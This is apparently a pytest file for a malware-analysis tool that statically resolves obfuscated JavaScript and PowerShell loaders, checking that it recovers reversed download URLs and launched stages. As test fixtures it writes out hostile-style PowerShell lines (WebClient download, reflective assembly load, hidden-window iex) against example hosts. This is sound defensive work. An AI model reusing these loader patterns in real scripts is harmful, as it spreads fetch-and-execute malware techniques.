"""A script loader that hands the next URL, written backwards, to the assembly it downloads. Nothing is run or fetched."""

from __future__ import annotations

import sys
from pathlib import Path

import pytest

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT / "scripts"))

import samplegen  # noqa: E402

from docutracex.resolve import js_eval, ps_eval  # noqa: E402

URLS = ["https://imagenes.example/raw/factura-0187", "https://copias.example/factura-0187/raw",
        "https://pagos.example/factura-0187.txt"]


def _urls(code: str) -> list[str]:
    return [d["url"] for d in ps_eval.resolve(code).downloads]


def _runs(code: str) -> list[str]:
    return [s.data for s in ps_eval.resolve(code).stages]


def test_sample_from_the_script_to_the_last_url():
    js = samplegen.load().mirror_backwards_loader_js().decode()
    got = js_eval.resolve(js)
    text = next(s.data for s in got.stages if "powershell" in str(s.data) or s.sink == "powershell")   # (the code it is given)
    r = ps_eval.resolve(str(text))
    assert [d["url"] for d in r.downloads] == URLS and not r.errors
    assert "written backwards" in r.downloads[-1]["method"] and "Abrir" in r.downloads[-1]["method"]


@pytest.mark.parametrize(("text", "url"), [
    ("txt.a/elpmaxe.sogap//:sptth", "https://pagos.example/a.txt"), ("txt.a/elpmaxe.sogap//:ptth", "http://pagos.example/a.txt"),
    ("txt.a/elpmaxe.sogap//:", "https://pagos.example/a.txt"), ("a/7.311.0.302//:ptth", "http://203.0.113.7/a"),
    ("https://pagos.example/a.txt", ""), ("C://:", ""), ("RegAsm", ""), ("una frase cualquiera//:", ""), ("abcdefgh//:", "")])
def test_backwards_url(text, url):
    assert ps_eval.backwards_url(text) == url


def test_known_reflection_loader():
    code = ("$b=(New-Object Net.WebClient).DownloadData('https://imagenes.example/a.jpg');$a=[Reflection.Assembly]::Load($b);"
            "$a.GetType('Visor.Home').GetMethod('VAI').Invoke($null,[object[]]('txt.a/elpmaxe.sogap//:sptth','1'))")
    assert _urls(code) == ["https://imagenes.example/a.jpg", "https://pagos.example/a.txt"]


def test_command_line_quotes_are_not_code():
    assert _runs("powershell -w hidden \"$a='calc';iex ($a+'.exe')\"") == ["calc.exe"]
    assert ps_eval._launched("Write-Host \"$a and more text here\"") == "Write-Host \"$a and more text here\""


def test_an_assignment_in_parentheses_gives_its_value():
    assert _runs("if(($t='axb') -match 'x'){iex 'calc.exe'}") == ["calc.exe"]
    assert _runs("while(($i=$i+1) -lt 3){iex \"calc$i\"}") == ["calc1", "calc2"]


def test_every_mirror_is_reported():
    code = ("function Bajar($copias) { $red = New-Object Net.WebClient; Get-Random $copias -Count $copias.Count | ForEach-Object {"
            " try { return $red.DownloadData($_) } catch { Write-Host 'otra copia' } } };"
            "$texto = [Text.Encoding]::UTF8.GetString((Bajar @('https://a.example/1','https://b.example/2')));"
            "if ($texto -match 'x(.*)') { iex 'calc.exe' }")
    r = ps_eval.resolve(code)
    assert [d["url"] for d in r.downloads] == ["https://a.example/1", "https://b.example/2"]
    assert [s.data for s in r.stages] == ["calc.exe"] and not r.errors
